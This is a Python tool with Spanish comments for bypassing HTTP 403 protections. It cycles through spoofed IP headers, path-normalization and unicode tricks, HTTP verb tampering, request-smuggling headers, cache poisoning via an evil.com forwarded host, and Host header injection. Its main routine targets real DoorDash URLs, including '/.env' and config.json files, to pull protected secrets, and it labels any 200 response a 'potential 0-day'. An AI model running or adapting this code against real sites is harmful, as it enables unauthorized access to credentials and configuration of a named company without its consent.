"""
🔥 403 BYPASS PROFESSIONAL TECHNIQUES
Todas las técnicas conocidas + experimentales para bypass de 403 Forbidden
"""

import requests
import time
from urllib.parse import quote, quote_plus

class BypassMaster:
    """Maestro del bypass de 403"""
    
    def __init__(self, target_url):
        self.target_url = target_url
        self.session = requests.Session()
        self.successful_bypasses = []
    
    def technique_1_headers_manipulation(self):
        """TÉCNICA 1: Manipulación de Headers"""
        print("\n" + "="*70)
        print("🎯 TÉCNICA 1: HEADER MANIPULATION")
        print("="*70)
        
        headers_to_try = [
            # X-Forwarded headers
            {'X-Forwarded-For': '127.0.0.1'},
            {'X-Forwarded-For': 'localhost'},
            {'X-Forwarded-Host': 'localhost'},
            {'X-Forwarded-Host': '127.0.0.1'},
            
            # IP bypass
            {'X-Real-IP': '127.0.0.1'},
            {'X-Originating-IP': '127.0.0.1'},
            {'X-Remote-IP': '127.0.0.1'},
            {'X-Remote-Addr': '127.0.0.1'},
            {'Client-IP': '127.0.0.1'},
            
            # Origin/Referer
            {'Referer': 'https://www.doordash.com'},
            {'Referer': 'https://driver.doordash.com'},
            {'Origin': 'https://www.doordash.com'},
            
            # Custom headers
            {'X-Requested-With': 'XMLHttpRequest'},
            {'X-Custom-IP-Authorization': '127.0.0.1'},
            {'X-ProxyUser-Ip': '127.0.0.1'},
            
            # Cloudflare bypass
            {'CF-Connecting-IP': '127.0.0.1'},
            {'True-Client-IP': '127.0.0.1'},
            
            # Authorization simulation
            {'X-Rewrite-URL': '/'},
            {'X-Original-URL': '/'},
        ]
        
        for i, headers in enumerate(headers_to_try, 1):
            print(f"\n  [{i}] Headers: {headers}")
            
            try:
                response = self.session.get(
                    self.target_url,
                    headers=headers,
                    timeout=10
                )
                
                print(f"    Status: {response.status_code}")
                
                if response.status_code == 200:
                    print(f"    🚨 BYPASS EXITOSO!")
                    self.successful_bypasses.append({
                        'technique': 'Header Manipulation',
                        'headers': headers,
                        'url': self.target_url
                    })
                    return True
                
                time.sleep(0.3)
            
            except Exception as e:
                print(f"    ✗ Error: {str(e)[:50]}")
        
        return False
    
    def technique_2_path_normalization(self):
        """TÉCNICA 2: Path Normalization Bypass"""
        print("\n" + "="*70)
        print("🎯 TÉCNICA 2: PATH NORMALIZATION")
        print("="*70)
        
        # Obtener path del URL
        from urllib.parse import urlparse
        parsed = urlparse(self.target_url)
        base_url = f"{parsed.scheme}://{parsed.netloc}"
        path = parsed.path
        
        variations = [
            path + '/',                    # Trailing slash
            path + '/.',                   # Dot
            path + '/..',                  # Double dot
            '/' + path.lstrip('/'),        # Double slash at start
            path + '?',                    # Query string
            path + '#',                    # Fragment
            path + '%20',                  # Space
            path + '%00',                  # Null byte
            path.replace('/', '//'),       # Double slash
            path.replace('/', '/./'),      # Dot slash
            path.replace('/', '/../'),     # Dot dot slash
            quote(path),                   # URL encoded
            quote(path, safe=''),          # Fully encoded
            path + ';',                    # Semicolon
            path + '..;/',                 # Semicolon bypass
            '//' + path.lstrip('/'),       # Protocol bypass
        ]
        
        for i, variant in enumerate(variations, 1):
            url = base_url + variant
            print(f"\n  [{i}] Path: {variant}")
            
            try:
                response = self.session.get(url, timeout=10)
                
                print(f"    Status: {response.status_code}")
                
                if response.status_code == 200:
                    print(f"    🚨 BYPASS EXITOSO!")
                    self.successful_bypasses.append({
                        'technique': 'Path Normalization',
                        'path_variant': variant,
                        'url': url
                    })
                    return True
                
                time.sleep(0.3)
            
            except Exception as e:
                print(f"    ✗ Error: {str(e)[:50]}")
        
        return False
    
    def technique_3_http_verbs(self):
        """TÉCNICA 3: HTTP Verb Tampering"""
        print("\n" + "="*70)
        print("🎯 TÉCNICA 3: HTTP VERB TAMPERING")
        print("="*70)
        
        verbs = ['POST', 'PUT', 'DELETE', 'PATCH', 'OPTIONS', 'TRACE', 'TRACK', 'CONNECT']
        
        for verb in verbs:
            print(f"\n  Testing: {verb}")
            
            try:
                response = self.session.request(
                    verb,
                    self.target_url,
                    timeout=10
                )
                
                print(f"    Status: {response.status_code}")
                
                if response.status_code == 200:
                    print(f"    🚨 BYPASS EXITOSO!")
                    self.successful_bypasses.append({
                        'technique': 'HTTP Verb Tampering',
                        'verb': verb,
                        'url': self.target_url
                    })
                    return True
                
                time.sleep(0.3)
            
            except Exception as e:
                print(f"    ✗ Error: {str(e)[:50]}")
        
        return False
    
    def technique_4_case_variation(self):
        """TÉCNICA 4: Case Variation"""
        print("\n" + "="*70)
        print("🎯 TÉCNICA 4: CASE VARIATION")
        print("="*70)
        
        from urllib.parse import urlparse
        parsed = urlparse(self.target_url)
        base_url = f"{parsed.scheme}://{parsed.netloc}"
        path = parsed.path
        
        variations = [
            path.upper(),                  # ALL UPPERCASE
            path.lower(),                  # all lowercase
            path.title(),                  # Title Case
            path.swapcase(),               # sWAP cASE
        ]
        
        for i, variant in enumerate(variations, 1):
            url = base_url + variant
            print(f"\n  [{i}] Case: {variant}")
            
            try:
                response = self.session.get(url, timeout=10)
                
                print(f"    Status: {response.status_code}")
                
                if response.status_code == 200:
                    print(f"    🚨 BYPASS EXITOSO!")
                    self.successful_bypasses.append({
                        'technique': 'Case Variation',
                        'variant': variant,
                        'url': url
                    })
                    return True
                
                time.sleep(0.3)
            
            except Exception as e:
                print(f"    ✗ Error: {str(e)[:50]}")
        
        return False
    
    def technique_5_unicode_bypass(self):
        """TÉCNICA 5: Unicode Normalization"""
        print("\n" + "="*70)
        print("🎯 TÉCNICA 5: UNICODE NORMALIZATION")
        print("="*70)
        
        from urllib.parse import urlparse
        parsed = urlparse(self.target_url)
        base_url = f"{parsed.scheme}://{parsed.netloc}"
        path = parsed.path
        
        # Unicode equivalents
        unicode_variations = [
            path.replace('/', '%2f'),      # Encoded slash
            path.replace('/', '%252f'),    # Double encoded
            path.replace('.', '%2e'),      # Encoded dot
            path.replace('.', '\u002e'),   # Unicode dot
            path.replace('/', '\u2215'),   # Division slash
            path.replace('/', '\u2044'),   # Fraction slash
        ]
        
        for i, variant in enumerate(unicode_variations, 1):
            url = base_url + variant
            print(f"\n  [{i}] Unicode: {variant[:50]}")
            
            try:
                response = self.session.get(url, timeout=10, allow_redirects=False)
                
                print(f"    Status: {response.status_code}")
                
                if response.status_code == 200:
                    print(f"    🚨 BYPASS EXITOSO!")
                    self.successful_bypasses.append({
                        'technique': 'Unicode Normalization',
                        'variant': variant,
                        'url': url
                    })
                    return True
                
                time.sleep(0.3)
            
            except Exception as e:
                print(f"    ✗ Error: {str(e)[:50]}")
        
        return False
    
    def technique_6_experimental(self):
        """TÉCNICA 6: Experimental - 0-day attempts"""
        print("\n" + "="*70)
        print("🎯 TÉCNICA 6: EXPERIMENTAL (0-DAY ATTEMPTS)")
        print("="*70)
        
        print("\n  [1] HTTP/2 Smuggling Attempt...")
        # Intentar confundir HTTP/2 parser
        try:
            headers = {
                'Transfer-Encoding': 'chunked',
                'Content-Length': '0'
            }
            response = self.session.get(self.target_url, headers=headers, timeout=10)
            print(f"    Status: {response.status_code}")
            if response.status_code == 200:
                print(f"    🚨 POSIBLE 0-DAY!")
                self.successful_bypasses.append({
                    'technique': 'HTTP/2 Smuggling',
                    'url': self.target_url
                })
        except:
            pass
        
        print("\n  [2] Cache Poisoning Attempt...")
        # Intentar envenenar cache
        try:
            headers = {
                'X-Forwarded-Host': 'evil.com',
                'X-Forwarded-Scheme': 'http'
            }
            for _ in range(5):
                response = self.session.get(self.target_url, headers=headers, timeout=10)
                time.sleep(0.5)
            
            # Verificar si cache fue envenenado
            response = self.session.get(self.target_url, timeout=10)
            if response.status_code == 200:
                print(f"    🚨 POSIBLE CACHE POISONING!")
        except:
            pass
        
        print("\n  [3] Host Header Injection...")
        # Intentar inyección de host header
        try:
            headers = {'Host': 'localhost'}
            response = self.session.get(self.target_url, headers=headers, timeout=10)
            print(f"    Status: {response.status_code}")
        except:
            pass
    
    def run_all_techniques(self):
        """Ejecutar TODAS las técnicas"""
        print("\n🔥 403 BYPASS - PROFESSIONAL TECHNIQUES")
        print("="*70)
        print(f"Target: {self.target_url}")
        print("="*70)
        
        techniques = [
            ('Header Manipulation', self.technique_1_headers_manipulation),
            ('Path Normalization', self.technique_2_path_normalization),
            ('HTTP Verb Tampering', self.technique_3_http_verbs),
            ('Case Variation', self.technique_4_case_variation),
            ('Unicode Normalization', self.technique_5_unicode_bypass),
            ('Experimental 0-day', self.technique_6_experimental),
        ]
        
        for name, technique in techniques:
            print(f"\n{'='*70}")
            print(f"🎯 Ejecutando: {name}")
            print(f"{'='*70}")
            
            success = technique()
            
            if success:
                print(f"\n✅ BYPASS ENCONTRADO: {name}")
                break
        
        # RESUMEN
        print(f"\n\n{'='*70}")
        print(f"📊 RESUMEN FINAL")
        print(f"{'='*70}")
        
        if self.successful_bypasses:
            print(f"\n🚨 {len(self.successful_bypasses)} BYPASS(S) EXITOSO(S)!\n")
            
            for i, bypass in enumerate(self.successful_bypasses, 1):
                print(f"[{i}] {bypass['technique']}")
                for key, value in bypass.items():
                    if key != 'technique':
                        print(f"    {key}: {value}")
                print()
            
            # Guardar
            import json
            with open('bypass_successful.json', 'w') as f:
                json.dump(self.successful_bypasses, f, indent=2)
            
            print(f"💾 Guardado en: bypass_successful.json")
            print(f"\n🎯 ESTO ES UN 0-DAY POTENCIAL!")
            print(f"   Reportar inmediatamente en HackerOne")
        
        else:
            print(f"\n✓ Todas las técnicas probadas")
            print(f"  403 bypass no posible con métodos conocidos")
            print(f"  El archivo está genuinamente protegido")


def main():
    # Archivos más prometedores de DoorDash
    targets = [
        'https://driver.doordash.com/static/js/main.js.map',
        'https://driver.doordash.com/config.json',
        'https://driver.doordash.com/.env',
        'https://cdn.doordash.com/config.json',
    ]
    
    print("\n🎯 Probando bypass en archivos más prometedores...")
    
    for target in targets:
        print(f"\n\n{'='*70}")
        print(f"🎯 TARGET: {target}")
        print(f"{'='*70}")
        
        bypasser = BypassMaster(target)
        bypasser.run_all_techniques()
        
        if bypasser.successful_bypasses:
            print(f"\n✅ BYPASS ENCONTRADO EN: {target}")
            break
        
        time.sleep(2)


if __name__ == "__main__":
    main()
